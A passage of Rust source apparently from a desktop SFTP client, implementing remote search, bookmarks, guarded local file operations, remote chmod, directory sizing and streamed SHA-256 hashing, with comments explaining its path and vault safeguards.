/// current one. `sftp_search_cancel` stops a search explicitly.
#[tauri::command]
pub async fn sftp_search(
    app: AppHandle,
    session_id: String,
    root_path: String,
    query: String,
    max_depth: Option<u32>,
    search_id: Option<String>,
) -> CmdResult<serde_json::Value> {
    use tauri::Emitter;
    let sftp = sftp_from_session(&app, &session_id)?;
    let max_depth = max_depth.unwrap_or(10).min(SEARCH_MAX_DEPTH);
    // The registry needs an id even for a caller that sent none (an older
    // renderer): it only has to be unique per session.
    let registry_id = search_id
        .clone()
        .unwrap_or_else(|| uuid::Uuid::new_v4().to_string());
    let cancel = app
        .state::<SftpRegistry>()
        .begin_search(&session_id, &registry_id);

    let app2 = app.clone();
    let emit: SearchEmit = Arc::new(move |payload| {
        let _ = app2.emit("sftp-search", payload);
    });
    let run = Arc::new(SearchRun {
        sftp,
        emit,
        session_id: session_id.clone(),
        search_id,
        needle: query.to_lowercase(),
        max_depth,
        cancel,
        matched: std::sync::atomic::AtomicUsize::new(0),
        scanned: std::sync::atomic::AtomicUsize::new(0),
        capped: std::sync::atomic::AtomicBool::new(false),
        started: std::time::Instant::now(),
    });
    let app3 = app.clone();
    tauri::async_runtime::spawn(async move {
        run_search(run, root_path).await;
        app3.state::<SftpRegistry>()
            .finish_search(&session_id, &registry_id);
    });
    Ok(serde_json::json!({ "ok": true }))
}

/// Stop the recursive search `search_id` of a session, if it is still the
/// session's current one (a late cancel for a replaced search does nothing).
/// The stopped walk ends with a `{done:true, cancelled:true}` event.
#[tauri::command]
pub fn sftp_search_cancel(
    app: AppHandle,
    session_id: String,
    search_id: String,
) -> CmdResult<serde_json::Value> {
    let cancelled = app
        .state::<SftpRegistry>()
        .cancel_search(&session_id, &search_id);
    Ok(serde_json::json!({ "ok": true, "cancelled": cancelled }))
}

// ─── bookmarks (per-server, settings-backed) ──────────────────────────────

/// A folder of a server that the user goes back to, with one on this computer
/// if both sides were open.
#[derive(Clone, Debug, PartialEq, serde::Deserialize, serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Bookmark {
    name: String,
    remote_path: String,
    local_path: Option<String>,
}

/// Whether the list `new` may take the place of `old`. The page sends all of
/// it, so one that was added and one that was edited are checked alike. What
/// is saved already is not looked at: an older version checked nothing, and
/// such a list could not be changed any more.
fn check_bookmarks(new: &[Bookmark], old: &[Bookmark]) -> Result<(), String> {
    let mut kept = old.to_vec();
    for b in new {
        if let Some(at) = kept.iter().position(|o| o == b) {
            kept.remove(at);
            continue;
        }
        if b.name.trim().is_empty() {
            return Err("A bookmark needs a name.".into());
        }
        let named = |list: &[Bookmark]| list.iter().filter(|o| o.name == b.name).count();
        if named(new) > named(old).max(1) {
            return Err(format!("A bookmark named \"{}\" is there already.", b.name));
        }
        if !b.remote_path.starts_with('/') {
            return Err("The remote folder of a bookmark must start with /.".into());
        }
        // Full on any system: the vault may have come from another one.
        let full = |p: &str| {
            let c = p.as_bytes();
            c[0] == b'/'
                || p.starts_with(r"\\")
                || (c.len() > 2
                    && c[0].is_ascii_alphabetic()
                    && c[1] == b':'
                    && matches!(c[2], b'/' | b'\\'))
        };
        if b.local_path
            .as_deref()
            .is_some_and(|p| !p.is_empty() && !full(p))
        {
            return Err("The local folder of a bookmark must be a full path.".into());
        }
    }
    Ok(())
}

#[tauri::command]
pub fn sftp_bookmarks_list(app: AppHandle, server_id: String) -> CmdResult<serde_json::Value> {
    let key = format!("sftp.bookmarks.{server_id}");
    let raw = app
        .state::<AppState>()
        .db
        .get_config(&key)
        .map_err(|e| e.to_string())?;
    let bookmarks: serde_json::Value = match raw {
        Some(s) => serde_json::from_str(&s).unwrap_or_else(|_| serde_json::json!([])),
        None => serde_json::json!([]),
    };
    Ok(serde_json::json!({ "ok": true, "bookmarks": bookmarks }))
}

#[tauri::command]
pub fn sftp_bookmarks_save(
    app: AppHandle,
    server_id: String,
    bookmarks: Vec<Bookmark>,
) -> CmdResult<serde_json::Value> {
    // A Quick connect that was not saved leaves nothing in the database.
    if crate::quick_connect::is_ephemeral_id(&server_id) {
        return Err("Save this server to keep bookmarks for it.".into());
    }
    let key = format!("sftp.bookmarks.{server_id}");
    let state = app.state::<AppState>();
    let old = state.db.get_config(&key).map_err(|e| e.to_string())?;
    let old = old
        .and_then(|s| serde_json::from_str::<Vec<Bookmark>>(&s).ok())
        .unwrap_or_default();
    check_bookmarks(&bookmarks, &old)?;
    let json = serde_json::to_string(&bookmarks).map_err(|e| e.to_string())?;
    state
        .db
        .set_config(&key, &json)
        .map_err(|e| e.to_string())?;
    Ok(serde_json::json!({ "ok": true }))
}

// ─── local pane listing (dual-pane mode) ───────────────────────────────────

/// Raw mode bits + owning uid/gid for a local file, mirroring what
/// [`sftp_list_dir`] gets for free from the remote server. Unix-only by
/// nature (Windows ACLs don't map onto a POSIX mode/uid/gid triple); on
/// other platforms the renderer just sees `null` for these three fields,
/// same as it would for an SFTP server that omitted them.
#[cfg(unix)]
fn local_owner_bits(md: &std::fs::Metadata) -> (Option<u32>, Option<u32>, Option<u32>) {
    use std::os::unix::fs::MetadataExt;
    (Some(md.mode()), Some(md.uid()), Some(md.gid()))
}

#[cfg(not(unix))]
fn local_owner_bits(_md: &std::fs::Metadata) -> (Option<u32>, Option<u32>, Option<u32>) {
    (None, None, None)
}

/// The drives of this computer (`C:\`), with which the local folder tree begins; none
/// where there are no drive letters. It asks the system for the letters and touches no
/// drive: a network drive could begin a sign-in, and one without a disk would wait.
#[cfg(windows)]
fn local_drives() -> Vec<String> {
    drive_roots(unsafe { windows_sys::Win32::Storage::FileSystem::GetLogicalDrives() })
}

#[cfg(not(windows))]
fn local_drives() -> Vec<String> {
    Vec::new()
}

/// `letters`: a bit for each drive, the lowest for A.
#[cfg(any(windows, test))]
fn drive_roots(letters: u32) -> Vec<String> {
    ('A'..='Z')
        .enumerate()
        .filter(|(bit, _)| letters & (1 << bit) != 0)
        .map(|(_, letter)| format!("{letter}:\\"))
        .collect()
}

/// List a local directory for the dual-pane local view. Uses the same entry
/// shape as the remote listing so the renderer can share its table renderer.
/// `drives`: see [`local_drives`].
///
/// Async with the filesystem work in `spawn_blocking` (A7-48): a plain `fn`
/// command runs on the MAIN thread, so listing a huge directory or an
/// unresponsive network/removable drive froze the whole window.
#[tauri::command]
pub async fn sftp_local_list(app: AppHandle, path: String) -> CmdResult<serde_json::Value> {
    local_list_in(app.state::<super::VaultPasswordStore>().inner(), path).await
}

/// [`sftp_local_list`] without the `AppHandle`. Like every other command that
/// touches the local disk for the user, it needs an unlocked vault: a page
/// must not enumerate directories on an unattended, auto-locked machine.
async fn local_list_in(
    vault: &super::VaultPasswordStore,
    path: String,
) -> CmdResult<serde_json::Value> {
    if vault.get().unwrap_or_default().is_empty() {
        return Err(CmdError("Vault is locked.".into()));
    }
    tokio::task::spawn_blocking(move || local_list_blocking(path))
        .await
        .map_err(|e| CmdError(format!("Listing failed: {e}")))?
}

fn local_list_blocking(path: String) -> CmdResult<serde_json::Value> {
    let dir = if path.is_empty() {
        dirs::home_dir().unwrap_or_default()
    } else {
        PathBuf::from(path)
    };
    if !dir.is_dir() {
        return Err(CmdError(format!("Not a directory: {}", dir.display())).into());
    }
    let mut entries: Vec<SftpEntry> = Vec::new();
    let rd = match std::fs::read_dir(&dir) {
        Ok(r) => r,
        Err(e) => return Err(CmdError(format!("read_dir failed: {e}")).into()),
    };
    for e in rd.flatten() {
        // `DirEntry::metadata` does not traverse a symlink on Unix (mirrors
        // `lstat`), matching the remote listing's semantics above.
        let Ok(md) = e.metadata() else { continue };
        let modified_ms = md
            .modified()
            .ok()
            .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
            .map(|d| d.as_millis() as i64);
        let (permissions, uid, gid) = local_owner_bits(&md);
        entries.push(SftpEntry {
            name: e.file_name().to_string_lossy().to_string(),
            is_dir: md.is_dir(),
            is_link: md.is_symlink(),
            size: if md.is_dir() { 0 } else { md.len() },
            modified_ms,
            permissions,
            uid,
            gid,
        });
    }
    entries.sort_by(|a, b| {
        b.is_dir
            .cmp(&a.is_dir)
            .then_with(|| a.name.to_lowercase().cmp(&b.name.to_lowercase()))
    });
    let home = dirs::home_dir().unwrap_or_default().display().to_string();
    Ok(serde_json::json!({
        "ok": true,
        "entries": entries,
        "path": dir.display().to_string(),
        "home": home,
        "drives": local_drives(),
    }))
}

/// Guard a local filesystem MUTATION (delete/rename/mkdir) on the local pane.
///
/// This is the destructive counterpart to [`validate_sftp_local_path_with`],
/// which only ever gated transfer SOURCES and DESTINATIONS. A renderer that can ask
/// the backend to delete an arbitrary local path has a capability the vault
/// lock does not take away, so the same boundaries apply: nothing inside the
/// app data directory (the vault database lives there), nothing inside a
/// system directory, and - as writes - none of the sensitive locations
/// (`~/.ssh`, SSHSpan's config directory, Startup folders, shell rc files).
/// The vault must also be unlocked, matching every other command that touches
/// the filesystem on the user's behalf.
fn validate_local_mutation(app: &AppHandle, path: &str) -> CmdResult<PathBuf> {
    require_unlocked(app)?;
    validate_local_target(path, LocalAccess::Write)
}

/// The filesystem-probing half of [`validate_local_mutation`] (everything but
/// the vault gate), so the async commands can run it inside `spawn_blocking`.
fn validate_local_target(path: &str, access: LocalAccess) -> CmdResult<PathBuf> {
    validate_local_target_with(path, access, &SensitiveLocations::current())
}

fn validate_local_target_with(
    path: &str,
    access: LocalAccess,
    sensitive: &SensitiveLocations,
) -> CmdResult<PathBuf> {
    validate_sftp_local_path_with(path, access, sensitive)?;
    let p = PathBuf::from(path);
    // A bare drive root (`C:\`) or `/` is technically absolute and outside the
    // app data dir, but "delete the root of the filesystem" is never what the
    // user meant and the recursive delete below would happily attempt it.
    if p.parent().is_none() {
        return Err("Refusing to operate on a filesystem root.".into());
    }
    Ok(p)
}

/// What a local delete must clear before anything is removed.
/// The write deny-list applies to the path itself; a delete must also not
/// take a protected location WITH it: deleting the home folder deleted
/// `~/.ssh`, the shell rc files and SSHSpan's data.
fn validate_local_delete_with(path: &str, sensitive: &SensitiveLocations) -> CmdResult<PathBuf> {
    let target = validate_local_target_with(path, LocalAccess::Write, sensitive)?;
    refuse_holding_folder(&target, "delete", sensitive)?;
    Ok(target)
}

/// What a local rename or move must clear, for both of its ends. Moving the
/// folder that holds `~/.ssh` away (its new name is on no list), writing into
/// it and moving it back got round every check; so did moving a prepared
/// folder into that place.
fn validate_local_rename_with(
    from: &str,
    to: &str,
    sensitive: &SensitiveLocations,
) -> CmdResult<(PathBuf, PathBuf)> {
    let src = validate_local_target_with(from, LocalAccess::Write, sensitive)?;
    let dst = validate_local_target_with(to, LocalAccess::Write, sensitive)?;
    refuse_holding_folder(&src, "move", sensitive)?;
    refuse_holding_folder(&dst, "replace", sensitive)?;
    Ok((src, dst))
}

/// Refuse to `verb` a folder that holds a protected location.
fn refuse_holding_folder(
    path: &std::path::Path,
    verb: &str,
    sensitive: &SensitiveLocations,
) -> CmdResult<()> {
    match sensitive.held_by(path) {
        Some(what) => Err(CmdError(format!(
            "{} contains {what}, so SSHSpan will not {verb} it. Choose the files or folders inside it instead.",
            path.display()
        ))),
        None => Ok(()),
    }
}

/// Serializes the local pane's renames and new folders - each checks that
/// its target name is free, then takes it. Off the main thread, two renames
/// to one name both passed the check, and the second replaced what the first
/// had put there (`std::fs::rename` replaces an existing file, and on Unix an
/// empty folder). Never held across an await.
static LOCAL_NAME_CHANGES: std::sync::Mutex<()> = std::sync::Mutex::new(());

fn lock_local_names() -> std::sync::MutexGuard<'static, ()> {
    LOCAL_NAME_CHANGES
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner)
}

/// Refuse the local `path` when something is there, also when that is not known. A link that
/// leads nowhere is something: `exists` says no to it.
fn local_name_is_free(path: &std::path::Path) -> CmdResult<()> {
    match tfq::local_entry(path) {
        Ok(None) => Ok(()),
        Ok(Some(_)) => {
            let name = path.file_name().unwrap_or(path.as_os_str());
            Err(already_exists(&name.to_string_lossy()))
        }
        Err(why) => Err(CmdError(why)),
    }
}

/// Create a directory on the LOCAL filesystem (dual-pane counterpart to
/// `sftp_mkdir`, which only ever creates remote directories). Async, with
/// the path checks and the mkdir on the blocking pool: file I/O -
/// a slow or network drive included - ran on the main thread.
#[tauri::command]
pub async fn sftp_local_mkdir(app: AppHandle, path: String) -> CmdResult<serde_json::Value> {
    super::run_blocking(move || {
        let dir = validate_local_mutation(&app, &path)?;
        let _names = lock_local_names();
        local_name_is_free(&dir)?;
        std::fs::create_dir(&dir).map_err(|e| CmdError(format!("Could not create folder: {e}")))?;
        Ok(serde_json::json!({ "ok": true }))
    })
    .await
}

/// Rename a LOCAL file/directory in its folder, or with `moves` move it into another one under the
/// name that it has: a drag onto a local folder, or "Move to...". A typed name never sets it. Both
/// endpoints are validated, so neither can be used to move a file INTO the app data directory.
/// Async, with the path checks and the rename on the blocking pool: file
/// I/O - a slow or network drive included - ran on the main thread.
#[tauri::command]
pub async fn sftp_local_rename(
    app: AppHandle,
    from: String,
    to: String,
    moves: Option<bool>,
) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    super::run_blocking(move || {
        let moves = moves.unwrap_or(false);
        local_rename_with(&from, &to, moves, &SensitiveLocations::current(), &|| {})
    })
    .await
}

/// [`sftp_local_rename`] on its blocking worker: the checks that the source
/// exists and the destination is free, and the rename, as one step under
/// [`LOCAL_NAME_CHANGES`]. `checked` runs between the destination check and
/// the rename (a test seam).
fn local_rename_with(
    from: &str,
    to: &str,
    moves: bool,
    sensitive: &SensitiveLocations,
    checked: &dyn Fn(),
) -> CmdResult<serde_json::Value> {
    let (src, dst) = validate_local_rename_with(from, to, sensitive)?;
    if !moves && src.parent() != dst.parent() {
        return Err("A new name cannot have a path in it.".into());
    }
    if moves && src.file_name() != dst.file_name() {
        return Err("A move does not change the name.".into());
    }
    let _names = lock_local_names();
    if src.symlink_metadata().is_err() {
        return Err(CmdError(format!("Not found: {}", src.display())));
    }
    local_name_is_free(&dst)?;
    checked();
    std::fs::rename(&src, &dst).map_err(|e| CmdError(local_rename_failed(&src, &e)))?;
    Ok(serde_json::json!({ "ok": true }))
}

/// Why a local rename failed. No system renames from one disk to another: nothing was moved then.
fn local_rename_failed(src: &std::path::Path, e: &std::io::Error) -> String {
    if e.kind() == std::io::ErrorKind::CrossesDevices {
        let name = src.file_name().unwrap_or(src.as_os_str()).to_string_lossy();
        return format!(
            "{name} was not moved: that folder is on another disk. Use the file manager."
        );
    }
    format!("Rename failed: {e}")
}

/// Delete a LOCAL file or directory. Directories are removed recursively, so
/// this is the most destructive command in the app; the renderer asks for
/// confirmation before it is reached, and the path gate above is the backend's
/// own boundary (a compromised renderer does not get to skip the dialog).
///
/// Async with the deletion in `spawn_blocking` (A7-48): `remove_dir_all` on a
/// big tree froze the window while it ran on the main thread.
#[tauri::command]
pub async fn sftp_local_remove(
    app: AppHandle,
    path: String,
    is_dir: bool,
) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    tokio::task::spawn_blocking(move || local_remove_blocking(&path, is_dir))
        .await
        .map_err(|e| CmdError(format!("Delete failed: {e}")))?
}

fn local_remove_blocking(path: &str, is_dir: bool) -> CmdResult<serde_json::Value> {
    let target = validate_local_delete_with(path, &SensitiveLocations::current())?;
    if !target.exists() {
        return Err(CmdError(format!("Not found: {}", target.display())).into());
    }
    // Re-check the resolved target, not just the string: a symlink inside an
    // allowed directory can point at a protected one, and removing through it
    // would reach the same files the path gate just refused. Mirrors the
    // canonicalized check `is_protected_upload_source` performs for uploads.
    if is_protected_upload_source(&target) {
        return Err("That path resolves into a protected location.".into());
    }
    let result = if is_dir {
        std::fs::remove_dir_all(&target)
    } else {
        std::fs::remove_file(&target)
    };
    result.map_err(|e| CmdError(format!("Delete failed: {e}")))?;
    Ok(serde_json::json!({ "ok": true }))
}

/// Open a local path's containing folder in the OS file manager
/// (Explorer/Finder/whatever the desktop provides). Read-only with respect to
/// the file: the app data and system-directory gates still apply so the
/// renderer cannot use this as a probe for locations it is not allowed to
/// name, and the vault must be unlocked like every other local-filesystem
/// command.
///
/// Opens the FOLDER rather than the item itself: `opener::open` on a file
/// launches it with its associated application, which for an executable is a
/// code-execution primitive - the same reason `system_open_external` refuses
/// non-inert extensions. The `reveal` variant of the crate would select the
/// item inside the folder, but it is behind a feature flag that pulls in new
/// dependencies (`url`, `dbus`) for a cosmetic difference, so this opens the
/// containing folder instead.
#[tauri::command]
pub fn sftp_local_open_folder(app: AppHandle, path: String) -> CmdResult<serde_json::Value> {
    // Revealing a folder neither reads nor writes anything, so only the base
    // rules apply - the write deny-list would refuse "open folder" on `~/.ssh`.
    require_unlocked(&app)?;
    let target = validate_local_target(&path, LocalAccess::Basic)?;
    if !target.exists() {
        return Err(CmdError(format!("Not found: {}", target.display())).into());
    }
    let folder = if target.is_dir() {
        target
    } else {
        target
            .parent()
            .ok_or_else(|| CmdError("That path has no containing folder.".into()))?
            .to_path_buf()
    };
    opener::open(&folder).map_err(|e| CmdError(e.to_string()))?;
    Ok(serde_json::json!({ "ok": true, "folder": folder.display().to_string() }))
}

/// Read the current permission bits of a remote path (prefill for the dialog).
#[tauri::command]
pub async fn sftp_get_permissions(
    app: AppHandle,
    session_id: String,
    path: String,
) -> CmdResult<serde_json::Value> {
    let sftp = sftp_from_session(&app, &session_id)?;
    let md = sftp
        .metadata(&path)
        .await
        .map_err(|e| describe_sftp_error("stat", e))?;
    Ok(serde_json::json!({ "ok": true, "mode": md.permissions }))
}

async fn chmod_one(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
    mode: u32,
) -> Result<(), String> {
    // SFTP v3 setstat applies only the fields present in the attrs; send a
    // fresh attrs carrying just the permission bits.
    let mut attrs = russh_sftp::protocol::FileAttributes::default();
    attrs.permissions = Some(mode);
    sftp.set_metadata(path, attrs)
        .await
        .map_err(|e| format!("{path}: {}", sftp_error_detail(e)))
}

/// What a path the user PICKED is - the root of a recursive chmod, of a
/// download or of a "Send to": STAT's type (a link is followed, like
/// `chmod -R` on a command-line link: the user chose it), else LSTAT's, else
/// whether it opens as a folder. A server whose STAT omits the type bits used
/// to get a silent root-only chmod that ignored the files/dirs scope, and a
/// folder it downloaded as if it were a file.
async fn picked_root_kind(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
    stat: &russh_sftp::protocol::FileAttributes,
) -> EntryKind {
    if let Some(kind) = classify_attrs(stat) {
        return kind;
    }
    if let Ok(lstat) = sftp.symlink_metadata(path).await {
        match classify_attrs(&lstat) {
            Some(EntryKind::Symlink) | None => {}
            Some(kind) => return kind,
        }
    }
    probe_folder(sftp, path).await
}

/// Change permission bits on a remote file/directory, optionally recursively.
///
/// A recursive run (A7-20) skips symbolic links, keeps going past entries the
/// server refuses, and reports what happened: `{ok, changed, failed: [...],
/// failedCount, skippedLinks}`. It is an error only when NOTHING was changed
/// and something failed (so a single refused path still reads as a failure).
/// Setuid/setgid/sticky bits in `mode` reach the path itself and the folders
/// a recursive run walks, never the files (or other non-folders) below it:
/// those get `mode & 0o777` (see [`chmod_path`]).
#[tauri::command]
pub async fn sftp_chmod(
    app: AppHandle,
    session_id: String,
    path: String,
    mode: u32,
    recursive: bool,
    apply_to: Option<String>, // "all" (default) | "files" | "dirs"
) -> CmdResult<serde_json::Value> {
    let sftp = sftp_from_session(&app, &session_id)?;
    let (apply_files, apply_dirs) = match apply_to.as_deref() {
        Some("files") => (true, false),
        Some("dirs") => (false, true),
        _ => (true, true),
    };
    chmod_path(&sftp, &path, mode, recursive, apply_files, apply_dirs)
        .await
        .map_err(CmdError)
}

/// [`sftp_chmod`] on an open SFTP session.
async fn chmod_path(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
    mode: u32,
    recursive: bool,
    apply_files: bool,
    apply_dirs: bool,
) -> Result<serde_json::Value, String> {
    let md = sftp
        .metadata(path)
        .await
        .map_err(|e| describe_sftp_error("stat", e).0)?;
    let root = if recursive {
        picked_root_kind(sftp, path, &md).await
    } else {
        EntryKind::File
    };
    if root == EntryKind::Unknown {
        // The renderer shows this as "<path>: <message>".
        return Err(
            "The server does not say whether this is a folder, so the change \
             cannot recurse into subdirectories here. Apply it without \"Recurse into \
             subdirectories\" to change this item only."
                .to_string(),
        );
    }

    let mut changed = 0u32;
    let mut outcome = ChmodOutcome::default();
    if root == EntryKind::Dir {
        // Where the picked folder leads now (a link the user picked is
        // followed, like `chmod -R` on one): the walk stays inside it.
        let root_real = sftp
            .canonicalize(path)
            .await
            .map_err(|e| format!("REALPATH {path} failed: {}", sftp_error_detail(e)))?;
        // Apply to the root path itself according to the dirs rule, then walk.
        if apply_dirs {
            chmod_one(sftp, path, mode).await?;
            changed += 1;
        }
        // Special bits go to folders only (the renderer's policy, now the
        // backend's own): a 2775 shared folder must not make every file below it
        // setgid, nor a 4755 one every file setuid. The renderer splits such
        // a mode only when the root's STAT reports a folder; this holds for a
        // server that leaves the type out as well.
        let file_mode = mode & 0o777;
        outcome = chmod_walk(
            path,
            &root_real,
            |dir| async move { list_remote_dir(sftp, &dir).await },
            |entry, kind| async move {
                let mode = if kind == EntryKind::Dir {
                    mode
                } else {
                    file_mode
                };
                chmod_one(sftp, &entry, mode).await
            },
            |dir, real| async move { still_resolves_to(sftp, &dir, &real).await },
            apply_files,
            apply_dirs,
        )
        .await;
        changed += outcome.changed;
    } else {
        chmod_one(sftp, path, mode).await?;
        changed += 1;
    }
    if changed == 0 && outcome.failed.total > 0 {
        return Err(outcome.failed.items.first().cloned().unwrap_or_default());
    }
    Ok(serde_json::json!({
        "ok": true,
        "changed": changed,
        "failedCount": outcome.failed.total,
        "failed": outcome.failed.into_vec(),
        "skippedLinks": outcome.skipped_links,
    }))
}

// ─── new empty file ────────────────────────────────────────────────────────

/// Create an empty remote file, never in the place of something.
#[tauri::command]
pub async fn sftp_touch(
    app: AppHandle,
    session_id: String,
    path: String,
) -> CmdResult<serde_json::Value> {
    let sftp = sftp_from_session(&app, &session_id)?;
    remote_touch(&sftp, &path).await?;
    Ok(serde_json::json!({ "ok": true, "path": path }))
}

/// Create the empty remote file `path` ([`sftp_touch`]). The server refuses a name that is
/// taken too (EXCLUDE): a file that comes after the check is not emptied.
async fn remote_touch(sftp: &crate::sftp::session::SftpSession, path: &str) -> CmdResult<()> {
    use russh_sftp::protocol::OpenFlags;
    remote_name_is_free(sftp, path).await?;
    let f = sftp
        .open_with_flags(
            path,
            OpenFlags::CREATE | OpenFlags::EXCLUDE | OpenFlags::WRITE,
        )
        .await
        .map_err(|e| describe_sftp_error("create", e))?;
    f.close()
        .await
        .map_err(|e| describe_sftp_io_error("close", e))
}

// ─── filesystem usage (statvfs@openssh.com) ───────────────────────────────

/// Free/total space for the filesystem holding `path`. Returns
/// `{supported:false}` when the server doesn't implement the extension.
#[tauri::command]
pub async fn sftp_fs_info(
    app: AppHandle,
    session_id: String,
    path: String,
) -> CmdResult<serde_json::Value> {
    let sftp = sftp_from_session(&app, &session_id)?;
    match sftp.fs_info(&path).await {
        Ok(Some(v)) => {
            let unit = if v.fragment_size > 0 {
                v.fragment_size
            } else {
                v.block_size
            };
            let total = unit.saturating_mul(v.blocks);
            let free = unit.saturating_mul(v.blocks_free);
            let avail = unit.saturating_mul(v.blocks_avail);
            let read_only = v.flags & 0x1 != 0; // SSH_FXE_STATVFS_ST_RDONLY
            Ok(serde_json::json!({
                "ok": true, "supported": true,
                "totalBytes": total, "freeBytes": free, "availBytes": avail,
                "readOnly": read_only,
            }))
        }
        Ok(None) => Ok(serde_json::json!({ "ok": true, "supported": false })),
        Err(e) => Err(describe_sftp_error("statvfs", e)),
    }
}

// ─── on-demand directory size ─────────────────────────────────────────────

/// Hard cap on entries scanned by [`sftp_dir_size`], shared with the
/// wall-clock cap below - whichever is hit first stops the walk. Sized the
/// same order of magnitude as [`expand_server_copy`]'s scan cap: an
/// interactive "get size" click should give an answer (even if `truncated`)
/// rather than hang the UI on a pathological tree.
const DIR_SIZE_MAX_ENTRIES: u64 = 50_000;
/// Wall-clock cap for [`sftp_dir_size`]'s walk.
const DIR_SIZE_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(120);

/// Pure cap check for [`sftp_dir_size`]'s walk, pulled out of the async loop
/// so the truncation condition can be unit-tested without a live session.
fn dir_size_capped(scanned: u64, elapsed: std::time::Duration) -> bool {
    elapsed >= DIR_SIZE_TIMEOUT || scanned >= DIR_SIZE_MAX_ENTRIES
}

/// Recursively total the size of a remote directory tree, on demand (the
/// renderer calls this only when the user asks for a folder's size - it is
/// never part of [`sftp_list_dir`], which would otherwise pay for a walk on
/// every navigation).
///
/// Classification is read straight off each `read_dir` entry's own
/// attributes rather than an extra per-entry stat round trip - SFTP's
/// SSH_FXP_READDIR already reports `lstat`-derived attributes (see the
/// [`SftpEntry`] doc comment), so this already satisfies "lstat only, never
/// follow a symlinked directory" for free: a symlink is counted as a leaf by
/// its own dirent size and never pushed onto the walk stack, so
/// `ln -s .. up` cannot recurse the walk into an ancestor.
///
/// Walked iteratively with an explicit queue (never unbounded recursion), a
/// path-visited set as an explicit cycle guard, and the entry/time caps
/// above; an unreadable subdirectory is skipped (already counted as a dir
/// from its parent's listing) rather than failing the whole call.
#[tauri::command]
pub async fn sftp_dir_size(
    app: AppHandle,
    session_id: String,
    path: String,
) -> CmdResult<serde_json::Value> {
    let sftp = sftp_from_session(&app, &session_id)?;
    let started = std::time::Instant::now();

    let mut queue: std::collections::VecDeque<String> = std::collections::VecDeque::new();
    queue.push_back(path);
    let mut visited: std::collections::HashSet<String> = std::collections::HashSet::new();

    let mut bytes: u64 = 0;
    let mut files: u64 = 0;
    let mut dirs: u64 = 0;
    let mut scanned: u64 = 0;
    let mut truncated = false;

    'walk: while let Some(dir) = queue.pop_front() {
        if !visited.insert(dir.clone()) {
            // Cycle guard: this exact path was already walked. Structurally
            // shouldn't happen (symlinked dirs are never enqueued below), but
            // stays as an explicit belt-and-braces check per entry point.
            continue;
        }
        let mut entries = match sftp.read_dir(&dir).await {
            Ok(e) => e,
            // Unreadable subdirectory (permission denied, vanished mid-walk,
            // ...): skip it, don't fail the whole size for one bad branch.
            Err(_) => continue,
        };
        while let Some(entry) = entries.next() {
            if dir_size_capped(scanned, started.elapsed()) {
                truncated = true;
                break 'walk;
            }
            let name = entry.file_name();
            if name == "." || name == ".." {
                continue;
            }
            scanned += 1;
            let md = entry.metadata();
            if md.is_symlink() {
                // A symlink is a leaf for sizing purposes - its own dirent
                // size - and is never traversed even when it points at a
                // directory.
                files += 1;
                bytes += md.size.unwrap_or(0);
            } else if md.is_dir() {
                dirs += 1;
                queue.push_back(format!("{}/{}", dir.trim_end_matches('/'), name));
            } else {
                files += 1;
                bytes += md.size.unwrap_or(0);
            }
        }
    }

    Ok(serde_json::json!({
        "ok": true,
        "bytes": bytes,
        "files": files,
        "dirs": dirs,
        "truncated": truncated,
    }))
}

// ─── remote SHA-256 ────────────────────────────────────────────────────────

/// Stream a remote file through SHA-256 without ever holding it whole in
/// memory, so a job can verify a large transfer without ballooning RSS. Used
/// by the transfer queue's opt-in post-transfer verification (which hashes
/// both the source and destination legs on their own channels).
///
/// Reads are clamped to the file's stated size in 256 KiB chunks - the same
/// clamp [`download_to_hashed`] uses - so the final read never crosses EOF (some
/// SFTP servers answer an over-read with SSH_FX_FAILURE instead of a short
/// read, which would otherwise fail a hash on the very last chunk). A server
/// that states no size gets the file read to its end - in the same chunks,
/// with no byte limit, as the transfer itself read it: an unknown size used
/// to count as 0, so the hash was that of an EMPTY file and every good copy
/// from or to such a server failed verification and was deleted. On such a
/// server a read that fails at the end is an error, never the
/// digest of a part. `cancel`, when given, is polled between chunks so a
/// cancelled queue job stops hashing promptly instead of running to
/// completion first.
pub(crate) async fn remote_sha256(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
    cancel: Option<&std::sync::atomic::AtomicBool>,
) -> Result<String, CmdError> {
    use sha2::{Digest, Sha256};
    use tokio::io::AsyncReadExt;

    // `None`: the server did not say - read to the end.
    let size = sftp
        .metadata(path)
        .await
        .map_err(|e| describe_sftp_error("stat", e))?
        .size;

    let mut remote_file = sftp
        .open(path)
        .await
        .map_err(|e| describe_sftp_error("open", e))?;

    if let Some(size) = size {
        remote_file.read_ahead(size);
    }

    let mut hasher = Sha256::new();
    let mut buf = vec![0u8; 256 * 1024];
    let mut done: u64 = 0;
    while size.is_none_or(|size| done < size) {
        if cancel.map(|c| c.load(Ordering::SeqCst)).unwrap_or(false) {
            return Err(CmdError("hash cancelled".into()));
        }
        let left = size.map_or(u64::MAX, |size| size - done);
        let want = usize::try_from(left).unwrap_or(usize::MAX).min(buf.len());
        let n = remote_file
            .read(&mut buf[..want])
            .await
            .map_err(describe_download_read_error)?;
        if n == 0 {
            break;
        }
        hasher.update(&buf[..n]);
        done += n as u64;
    }
    // Same tolerant-close reasoning as `download_to_hashed`: the hash is already
    // computed from the bytes actually read, so a CLOSE failure on an
    // otherwise-complete read is a warning, not a failure.
    if let Err(e) = remote_file.close().await {
        log::warn!("[sshspan-sftp] close after hashing {path}: {e}");
    }
    Ok(format!("{:x}", hasher.finalize()))
}

/// SHA-256 of a remote file read to its END (for a server that reports no
/// size, where [`remote_sha256`]'s size clamp cannot work), or `None` once it
/// is larger than `cap` bytes.
async fn remote_sha256_capped(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
    cap: u64,
) -> Result<Option<String>, String> {
    use sha2::{Digest, Sha256};
    use tokio::io::AsyncReadExt;
    let mut file = sftp.open(path).await.map_err(sftp_error_detail)?;
    let mut hasher = Sha256::new();
    let mut buf = vec![0u8; 256 * 1024];
    let mut total: u64 = 0;
    let digest = loop {
        let n = match file.read(&mut buf).await {
            Ok(n) => n,
            Err(e) => {
                let _ = file.close().await;
                return Err(describe_download_read_error(e).0);
            }
        };
        if n == 0 {
